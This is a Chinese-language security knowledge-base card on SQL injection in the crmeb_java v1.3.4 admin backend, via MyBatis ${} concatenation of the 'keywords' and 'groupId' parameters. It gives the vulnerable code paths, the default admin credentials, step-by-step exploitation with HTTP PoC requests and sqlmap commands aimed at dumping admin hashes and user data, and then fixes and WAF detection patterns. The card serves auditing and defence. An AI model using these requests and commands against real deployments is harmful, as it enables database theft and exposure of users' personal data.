---
id: web-generic-sqli-crmeb-java-mybatis-dollar-concat-injection
title: crmeb_java 后台多处 MyBatis ${} 拼接注入：订单核销 keywords 与用户列表 groupId 直接进 where
type: scenario
domain: web
path: web/generic/sqli
technique: crmeb-java-mybatis-where-dollar-concat-sqli
tags:
- sqli
- mybatis
- java
- crmeb
- springboot
- keywords
- groupid
- where-concat
- admin
- sqlmap
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1069
  verified_at: '2026-12-11T15:09:49+08:00'
  notes: 已对照原文与截图22/23/31/32/33核对：订单核销getWriteOffList的keywords拼接（dateLimit经DateUtil转换、storeId为Integer不可注）、/api/admin/system/store/order/list与/api/admin/user/list的groupId=${groupId}、sqlmap结果MySQL>=5.6布尔/报错/时间/UNION均与卡片一致；修正『默认口令』表述为『初始化数据中的默认账号』；无来源/URL泄漏
url: /docs/web/generic/sqli/web-generic-sqli-crmeb-java-mybatis-dollar-concat-injection/
draft: false
kb_aliases:
- crmeb_java SQL注入
- 订单核销 keywords 注入
- 用户列表 groupId 注入
- MyBatis where 字符串拼接
- ${where} 注入
- 后台列表注入
---

## 一句话结论

crmeb_java v1.3.4 的后台列表功能把请求参数直接拼进 `where` 字符串，再以 `${where}`/`${groupId}` 形式交给 MyBatis mapper 做字符串替换（而非参数绑定）：订单核销列表的 `keywords` 和用户列表的 `groupId` 两处均可注入，原文用 sqlmap 确认了 MySQL 布尔、报错、时间盲注与 UNION，后台账号可直接拖库。

## 原理

- MyBatis 的 `${}` 是字符串替换，map 中的值会原样插入 SQL 文本；只有 `#{}` 才是预编译参数绑定。mapper XML 中出现 `... u.group_id in (${groupId})`、`where ${where}` 时就等于把拼接权交给调用方。
- 订单核销：`SystemWriteOffOrderServiceImpl.getWriteOffList` 以固定 `is_del = 0 and shipping_type = 2` 初始化 `where`，`keywords` 非空时执行 `where += " and (real_name like '%"+keywords+"%' or user_phone = '"+keywords+"' or order_id = '"+keywords+"')"`；`dateLimit` 先经 `DateUtil.getDateLimit` 解析成时间对象、`storeId` 是 Integer，均不可注入，`keywords` 是唯一可控拼接点。该 `where` 被传入 `StoreOrderDao.getRefundPrice/getRefundTotal/getTotalPrice` 的 `${where}` 查询。
- 用户列表：`UserSearchRequest.groupId` 是 String，`UserServiceImpl.getList` 在非空时 `map.put("groupId", request.getGroupId())`，`UserMapper.findAdminList` 中 `and u.group_id in (${groupId})` 直接拼接；同类 mapper 还有 `${tagIdSql}`、`${isPromoter}`、`${sort}` 等替换点。
- 两处接口均带 `@PreAuthorize`（`admin:system:order:list` / `admin:user:list`），属于后台低权运营账号即可触达的注入面；若数据库账号权限过高，可进一步读写文件或经 MySQL 特性升级为命令执行。

## 触发条件

- 目标为 crmeb_java v1.3.4（原文审计版本）且后台接口未做加固。
- 攻击者持有可访问对应列表接口的后台账号（拥有 `admin:system:order:list` 或 `admin:user:list` 权限）；沿用初始化数据中的默认账号 `admin/123456` 未修改时可直接获得入口。
- 数据库为 MySQL；关键字过滤/预编译修复未生效。
- `keywords` 需非空才进入拼接分支；`groupId` 需非空。

## 利用步骤

1. 登录后台拿到会话/Authorization，确认可访问订单核销列表与用户管理页。
2. 订单核销列表：在“关键字”搜索框输入测试串（如 `caigosec'`），抓包得到 `POST /api/admin/system/store/order/list?keywords=...&storeId=&dateLimit=&page=1&limit=20`；观察 SQL 监控/错误，确认关键字进入 where。
3. 用户列表：`GET /api/admin/user/list?groupId=123&page=1&limit=15`，对 `groupId` 做引号/括号闭合测试。
4. 用 sqlmap 加载抓到的请求（`-r req.txt -p keywords` 或 `-p groupId`），确认注入类型与 DBMS：原文结果为 MySQL >= 5.6，布尔/报错/时间/UNION 均可用。
5. 枚举 schemas/tables，导出管理员哈希、用户手机号等数据；结合数据库权限评估文件读写等后续利用。

## PoC

```http
POST /api/admin/system/store/order/list?keywords=caigosec'&storeId=&dateLimit=&page=1&limit=20 HTTP/1.1
Host: target:8080
Authorization: <后台会话或 token>
Content-Type: application/json
```

```http
GET /api/admin/user/list?groupId=123&page=1&limit=15 HTTP/1.1
Host: target:8080
Authorization: <后台会话或 token>
```

```bash
# 将上述请求保存为 req.txt 后
sqlmap -r req.txt -p keywords --batch --dbms mysql --level 5 --risk 3
sqlmap -r req_user.txt -p groupId --batch --dbms mysql --level 5 --risk 3
```

```text
预期：sqlmap 识别出 WHERE 子句注入（boolean-based blind / error-based / time-based / UNION），
可枚举 information_schema 并导出业务库数据。
```

## 变体与关联

- 变体：同一项目 mapper XML 中还有多处 `${}`（`${tagIdSql}`、`${sort}`、`${sortValue}`、`${level}` 等），审计时应逐个确认参数是否外部可控；`sort`/`order by` 场景常配合白名单缺失注入。
- 变体：`where` 片段由多个 if 分支拼接时，除关键字外还要检查经 `DateUtil`、类型转换处理过的参数，避免把已转换的参数误判为注入点。
- 关联：[[web-generic-auth-mybatis-dollar-param-login-union-session-bypass]]（MyBatis `${}` 登录绕过）、[[web-generic-sqli-bastion-ssh-auth-password-postgres-copy-program-rce]]（另一类 where 拼接注入入口）、[[code-analysis-sast-mybatis-mapper-sql-concat-sink-extraction]]（mapper 拼接 sink 的静态审计方法）。
- 边界：需后台权限；`#{}` 参数绑定或对 `groupId` 做数字强校验、对 `keywords` 转义后可修复；数据库账号最小权限可限制注入后果。

## 检测与防御

- 修复：把 `${}` 改为 `#{}`；`in` 列表按数字数组校验后重建占位符；`like` 用 `concat('%', #{keywords}, '%')`；排序列用白名单映射，禁止请求值直接进入 SQL。
- 加固：后台默认口令强制修改，运营账号最小权限；数据库账号只授业务库所需 DML，禁用 FILE 等高危权限。
- 检测：静态扫描 mapper XML 中的 `${` 并人工确认来源；WAF/日志关注 `keywords`、`groupId` 中的引号、`and 1=1`、`sleep(`、`extractvalue(` 等；audit 后台 4xx/5xx 与异常查询量。
